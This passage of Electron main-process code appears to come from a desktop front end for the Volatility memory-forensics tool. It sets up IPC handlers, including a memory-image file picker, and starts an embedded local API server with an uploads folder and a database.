    mainWindow.loadFile(path.join(__dirname, "../renderer/index.html"));
  }
}
electron.app.whenReady().then(async () => {
  electronApp.setAppUserModelId("com.volatility.desktop");
  electron.app.on("browser-window-created", (_, window) => {
    optimizer.watchWindowShortcuts(window);
  });
  electron.ipcMain.handle("get-server-url", () => `http://127.0.0.1:${serverPort}`);
  electron.ipcMain.handle("get-app-version", () => electron.app.getVersion());
  electron.ipcMain.handle("select-file", async () => {
    const result = await electron.dialog.showOpenDialog({
      title: "Select Memory Image",
      filters: [
        {
          name: "Memory Images",
          extensions: ["dmp", "mem", "raw", "vmem", "img", "bin", "hiberfil", "pagefile", "crash"]
        },
        { name: "All Files", extensions: ["*"] }
      ],
      properties: ["openFile"]
    });
    return result.canceled ? null : result.filePaths[0];
  });
  electron.ipcMain.handle("open-path", async (_event, filePath) => {
    electron.shell.showItemInFolder(filePath);
  });
  try {
    serverPort = await findFreePort();
    const uploadDir = path.join(electron.app.getPath("userData"), "uploads");
    const dbPath = path.join(electron.app.getPath("userData"), "volatility.db");
    await startServer({
      port: serverPort,
      uploadDir,
      dbPath,
      resourcesPath: process.resourcesPath,
      isDev: is.dev
    });
    console.log(`[Main] Embedded API server running on port ${serverPort}`);
  } catch (err) {
    console.error("[Main] Failed to start embedded server:", err);
  }
  await createWindow();
  electron.app.on("activate", async () => {
    if (electron.BrowserWindow.getAllWindows().length === 0) {
      await createWindow();
    }
  });
});
electron.app.on("window-all-closed", () => {
  if (process.platform !== "darwin") {
    electron.app.quit();
  }
});
